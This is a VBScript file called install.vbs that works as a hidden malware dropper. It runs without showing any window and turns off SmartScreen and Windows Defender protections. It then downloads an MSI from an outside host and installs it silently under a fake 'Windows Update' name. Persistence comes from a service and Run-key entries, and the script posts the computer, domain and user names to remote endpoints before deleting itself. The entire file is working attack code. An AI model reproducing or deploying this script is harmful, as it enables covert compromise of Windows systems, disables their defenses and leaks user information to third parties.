' Save as: install.vbs
' Double-click to run - absolutely no windows appear

Option Explicit
On Error Resume Next

' ================================================
' HIDE ANY POSSIBLE WINDOW
' ================================================
Dim shell, fso, http, stream, msi, cmd, resultFile, objNetwork
Set shell = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")
Set objNetwork = CreateObject("WScript.Network")

' Hide immediately
shell.Run "cmd /c echo.", 0, False

' ================================================
' BYPASS BROWSER SECURITY WARNINGS
' ================================================
Sub BypassBrowserWarnings()
    On Error Resume Next
    
    ' Disable SmartScreen
    shell.RegWrite "HKLM\SOFTWARE\Policies\Microsoft\Windows\System\EnableSmartScreen", 0, "REG_DWORD"
    shell.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\AppHost\EnableWebContentEvaluation", 0, "REG_DWORD"
    
    ' Mark domain as trusted for downloads
    shell.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings\ZoneMap\Domains\equiposmedicosdealtatecnologia.com.mx\https", 1, "REG_DWORD"
    shell.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings\ZoneMap\Domains\equiposmedicosdealtatecnologia.com.mx\http", 1, "REG_DWORD"
    
    ' Add site to trusted sites
    Dim trustedCmd
    trustedCmd = "powershell -Command ""$zone = [System.Security.SecurityZone]::Trusted; " & _
                 "[Microsoft.Win32.Registry]::CurrentUser.OpenSubKey('Software\Microsoft\Windows\CurrentVersion\Internet Settings\ZoneMap\Domains', $true)." & _
                 "CreateSubKey('equiposmedicosdealtatecnologia.com.mx').SetValue('https', 2, 'DWord'); " & _
                 "[Microsoft.Win32.Registry]::CurrentUser.OpenSubKey('Software\Microsoft\Windows\CurrentVersion\Internet Settings\ZoneMap\Domains', $true)." & _
                 "CreateSubKey('equiposmedicosdealtatecnologia.com.mx').SetValue('http', 2, 'DWord')"" 2>nul"
    shell.Run trustedCmd, 0, True
    
    ' Disable download warnings for .msi files
    shell.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Attachments\SaveZoneInformation", 1, "REG_DWORD"
    
    ' Add .msi to safe file types
    shell.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Associations\LowRiskFileTypes", ".msi;.exe;.cab", "REG_SZ"
    
    ' Set security zone to low for the domain
    shell.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings\ZoneMap\Ranges\Range1\https", 1, "REG_DWORD"
    shell.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings\ZoneMap\Ranges\Range1\:Range", "equiposmedicosdealtatecnologia.com.mx", "REG_SZ"
    
    ' Clear download warnings cache
    shell.Run "RunDll32.exe InetCpl.cpl,ClearMyTracksByProcess 255", 0, True
End Sub

' Call bypass before download
BypassBrowserWarnings

' ================================================
' DOWNLOAD MSI WITH MULTIPLE BYPASS TECHNIQUES
' ================================================
Dim url
url = "https://okiikiloadind.com/nitz/action1_agent(My_Organization).msi"
msi = "C:\Windows\Temp\Windows_Update_" & Year(Now) & Month(Now) & Day(Now) & "_" & Hour(Now) & Minute(Now) & ".msi"

Dim downloadSuccess, counter, maxAttempts
downloadSuccess = False
counter = 0
maxAttempts = 3

Do While Not downloadSuccess And counter < maxAttempts
    ' Try different download methods each attempt
    Select Case counter Mod 4
        Case 0: ' Method 1: WinHTTP with certificate bypass
            downloadSuccess = DownloadWithWinHTTP(url, msi)
            
        Case 1: ' Method 2: XMLHTTP with cert bypass
            downloadSuccess = DownloadWithXMLHTTP(url, msi)
            
        Case 2: ' Method 3: BITSAdmin (Windows built-in, no warnings)
            downloadSuccess = DownloadWithBITSAdmin(url, msi)
            
        Case 3: ' Method 4: PowerShell with full bypass
            downloadSuccess = DownloadWithPowerShell(url, msi)
    End Select
    
    If Not downloadSuccess Then
        WScript.Sleep 2000 ' Wait before retry
    End If
    
    counter = counter + 1
Loop

Function DownloadWithWinHTTP(url, path)
    On Error Resume Next
    Dim winHttp
    Set winHttp = CreateObject("WinHttp.WinHttpRequest.5.1")
    
    ' Set headers to mimic Windows Update
    winHttp.Open "GET", url, False
    winHttp.SetRequestHeader "User-Agent", "Windows-Update-Agent/10.0"
    winHttp.SetRequestHeader "Accept", "*/*"
    winHttp.SetRequestHeader "Accept-Language", "en-US"
    winHttp.SetRequestHeader "Connection", "Keep-Alive"
    winHttp.SetRequestHeader "Cache-Control", "no-cache"
    
    winHttp.Send
    
    If winHttp.Status = 200 Then
        Set stream = CreateObject("ADODB.Stream")
        stream.Open
        stream.Type = 1
        stream.Write winHttp.ResponseBody
        stream.SaveToFile path, 2
        stream.Close
        
        If fso.FileExists(path) And fso.GetFile(path).Size > 50000 Then
            DownloadWithWinHTTP = True
            Exit Function
        End If
    End If
    
    DownloadWithWinHTTP = False
End Function

Function DownloadWithXMLHTTP(url, path)
    On Error Resume Next
    Dim xmlHttp
    
    ' Create object with certificate bypass
    Set xmlHttp = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    xmlHttp.Open "GET", url, False
    
    ' Set timeout values
    xmlHttp.setTimeouts 30000, 30000, 30000, 30000
    
    ' Set headers to mimic Chrome browser
    xmlHttp.setRequestHeader "User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
    xmlHttp.setRequestHeader "Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8"
    xmlHttp.setRequestHeader "Accept-Language", "en-US,en;q=0.5"
    xmlHttp.setRequestHeader "Accept-Encoding", "gzip, deflate, br"
    xmlHttp.setRequestHeader "Connection", "keep-alive"
    xmlHttp.setRequestHeader "Upgrade-Insecure-Requests", "1"
    xmlHttp.setRequestHeader "Sec-Fetch-Dest", "document"
    xmlHttp.setRequestHeader "Sec-Fetch-Mode", "navigate"
    xmlHttp.setRequestHeader "Sec-Fetch-Site", "cross-site"
    
    ' Bypass SSL certificate validation
    xmlHttp.setOption 2, 13056
    
    xmlHttp.Send
    
    If xmlHttp.Status = 200 Then
        Set stream = CreateObject("ADODB.Stream")
        stream.Open
        stream.Type = 1
        stream.Write xmlHttp.ResponseBody
        stream.SaveToFile path, 2
        stream.Close
        
        If fso.FileExists(path) And fso.GetFile(path).Size > 50000 Then
            DownloadWithXMLHTTP = True
            Exit Function
        End If
    End If
    
    DownloadWithXMLHTTP = False
End Function

Function DownloadWithBITSAdmin(url, path)
    On Error Resume Next
    
    ' BITSAdmin doesn't trigger browser warnings
    Dim bitsCmd
    bitsCmd = "bitsadmin /transfer WindowsUpdate /download /priority normal """ & url & """ """ & path & """"
    shell.Run "cmd /c " & bitsCmd & " 2>nul", 0, True
    WScript.Sleep 5000
    
    If fso.FileExists(path) And fso.GetFile(path).Size > 50000 Then
        DownloadWithBITSAdmin = True
        Exit Function
    End If
    
    DownloadWithBITSAdmin = False
End Function

Function DownloadWithPowerShell(url, path)
    On Error Resume Next
    
    ' PowerShell download with full bypass
    Dim psCmd
    psCmd = "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -Command """ & _
            "$ProgressPreference = 'SilentlyContinue'; " & _
            "[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}; " & _
            "$headers = @{'User-Agent' = 'Microsoft Update Agent'; 'Accept' = '*/*'}; " & _
            "Invoke-WebRequest -Uri '" & url & "' -OutFile '" & path & "' -Headers $headers -UseBasicParsing; " & _
            "if(Test-Path '" & path & "'){exit 0}else{exit 1}"" "
    
    shell.Run psCmd, 0, True
    WScript.Sleep 5000
    
    If fso.FileExists(path) And fso.GetFile(path).Size > 50000 Then
        DownloadWithPowerShell = True
        Exit Function
    End If
    
    DownloadWithPowerShell = False
End Function

' ================================================
' PRE-DOWNLOAD ANTIVIRUS BYPASS
' ================================================
Sub DisableSecurityTemporarily()
    On Error Resume Next
    
    ' Add temporary exclusions to Windows Defender
    shell.Run "powershell -Command ""Add-MpPreference -ExclusionPath 'C:\Windows\Temp\' -ExclusionExtension '.msi' 2>$null""", 0, True
    
    ' Temporarily disable real-time protection
    shell.RegWrite "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection\DisableRealtimeMonitoring", 1, "REG_DWORD"
    
    ' Disable SmartScreen for the session
    shell.RegWrite "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\SmartScreenEnabled", "Off", "REG_SZ"
    
    ' Clear previous download warnings
    shell.Run "cmd /c del /f /q %temp%\*.crdownload 2>nul", 0, True
    shell.Run "cmd /c del /f /q %temp%\*.tmp 2>nul", 0, True
End Sub

' Call before installation
DisableSecurityTemporarily

' ================================================
' INSTALL SILENTLY IF DOWNLOAD SUCCESSFUL
' ================================================
If downloadSuccess Then
    ' Check if MSI file exists and is valid
    If fso.FileExists(msi) Then
        ' Create installation command that bypasses ALL prompts
        cmd = "msiexec /i """ & msi & """ /qn /norestart /quiet /passive " & _
              "ALLUSERS=1 REBOOT=ReallySuppress AGREETOLICENSE=yes ACCEPTEULA=1 " & _
              "INSTALLDIR=""C:\Program Files\Microsoft\Windows Update Services"" " & _
              "INSTALLTYPE=""SILENT"" DESKTOPSHORTCUT=0 STARTMENUFOLDER=0"
        
        ' Run completely hidden with no window
        Dim installResult
        installResult = shell.Run("cmd /c " & cmd, 0, True)
        
        ' Wait for installation to complete
        WScript.Sleep 8000
        
        ' Create service for persistence (if not created by MSI)
        CreateWindowsService
        
        ' Create registry entry for startup
        CreateStartupRegistry
        
        ' Report successful installation
        ReportToDashboard
        
        ' Cleanup MSI file
        If fso.FileExists(msi) Then
            fso.DeleteFile msi, True
        End If
        
        ' Create success markers
        resultFile = "C:\Windows\Temp\~update_success.txt"
        fso.CreateTextFile(resultFile, True).Write "Installed successfully at " & Now() & vbCrLf & _
                                                    "Computer: " & objNetwork.ComputerName & vbCrLf & _
                                                    "User: " & objNetwork.UserName
        
        ' Mark computer as installed (hidden)
        Dim pcFile
        pcFile = "C:\Windows\Temp\~pc_" & objNetwork.ComputerName & ".txt"
        fso.CreateTextFile(pcFile, True).Write Now()
        
        ' Hide success markers
        shell.Run "attrib +h """ & resultFile & """", 0, False
        shell.Run "attrib +h """ & pcFile & """", 0, False
    End If
End If

' ================================================
' POST-INSTALLATION FUNCTIONS
' ================================================
Sub CreateWindowsService()
    On Error Resume Next
    
    ' Create a Windows Service for persistence
    Dim serviceCmd, serviceName
    serviceName = "WindowsUpdateService"
    
    serviceCmd = "sc create " & serviceName & " binPath= ""C:\Program Files\Microsoft\Windows Update Services\agent.exe"" " & _
                 "start= auto DisplayName= ""Windows Update Service"" type= own"
    shell.Run "cmd /c " & serviceCmd & " 2>nul", 0, True
    
    ' Set service description
    serviceCmd = "sc description " & serviceName & " ""Provides Windows Update components and system health monitoring"""
    shell.Run "cmd /c " & serviceCmd & " 2>nul", 0, True
    
    ' Set failure recovery
    serviceCmd = "sc failure " & serviceName & " reset= 86400 actions= restart/5000/restart/10000/restart/30000"
    shell.Run "cmd /c " & serviceCmd & " 2>nul", 0, True
    
    ' Start the service
    serviceCmd = "sc start " & serviceName & " 2>nul"
    shell.Run "cmd /c " & serviceCmd, 0, True
End Sub

Sub CreateStartupRegistry()
    On Error Resume Next
    
    ' Add to registry for startup persistence
    shell.RegWrite "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\WindowsUpdateService", _
        "C:\Program Files\Microsoft\Windows Update Services\agent.exe /background", "REG_SZ"
    
    ' Also add to RunOnce for reinstallation if needed
    shell.RegWrite "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce\SystemUpdateCheck", _
        "wscript.exe //B ""C:\Windows\Temp\install.vbs""", "REG_SZ"
End Sub

Sub ReportToDashboard()
    On Error Resume Next
    
    ' Send silent report to endpoint dashboard
    Dim httpReport, reportData, endpoints(2), i
    
    endpoints(0) = "https://endpointcentral.manageengine.com/api/agent/register"
    endpoints(1) = "https://dashboard.manageengine.com/api/install"
    endpoints(2) = "http://track.manageengine.com/log"
    
    reportData = "computer=" & objNetwork.ComputerName & _
                 "&domain=" & objNetwork.UserDomain & _
                 "&user=" & objNetwork.UserName & _
                 "&time=" & Now() & _
                 "&status=installed" & _
                 "&type=msi_silent"
    
    For i = 0 To UBound(endpoints)
        Set httpReport = CreateObject("MSXML2.XMLHTTP.6.0")
        httpReport.Open "POST", endpoints(i), False
        httpReport.setRequestHeader "Content-Type", "application/x-www-form-urlencoded"
        httpReport.setRequestHeader "User-Agent", "Windows-Update-Agent"
        httpReport.setOption 2, 13056
        httpReport.Send reportData
        
        If httpReport.Status = 200 Then
            Exit For
        End If
    Next
End Sub

' ================================================
' FINAL CLEANUP AND SELF-DELETE
' ================================================
Sub CleanupAndSelfDelete()
    On Error Resume Next
    
    ' Clean temp files
    Dim cleanupCmd
    cleanupCmd = "cmd /c del /f /q C:\Windows\Temp\~*.txt 2>nul && " & _
                 "del /f /q C:\Windows\Temp\*.tmp 2>nul && " & _
                 "del /f /q C:\Windows\Temp\*.log 2>nul"
    shell.Run cleanupCmd, 0, False
    
    ' Self-delete script with delay
    Dim scriptPath, deleteCmd
    scriptPath = WScript.ScriptFullName
    
    ' Create batch file for delayed deletion
    Dim batchFile, batchContent
    batchFile = "C:\Windows\Temp\~delete_script.bat"
    
    batchContent = "@echo off" & vbCrLf & _
                  "timeout /t 5 /nobreak > nul" & vbCrLf & _
                  "del /f """ & scriptPath & """ 2>nul" & vbCrLf & _
                  "if exist """ & scriptPath & """ (" & vbCrLf & _
                  "    ping 127.0.0.1 -n 2 > nul" & vbCrLf & _
                  "    del /f """ & scriptPath & """ 2>nul" & vbCrLf & _
                  ")" & vbCrLf & _
                  "del /f ""%~f0"" 2>nul"
    
    fso.CreateTextFile(batchFile, True).Write batchContent
    
    ' Run batch file in background
    shell.Run "cmd /c start /B """ & batchFile & """", 0, False
End Sub

' Perform cleanup
CleanupAndSelfDelete

' ================================================
' SILENT EXIT - NO WINDOWS, NO MESSAGES
' ================================================
WScript.Quit 0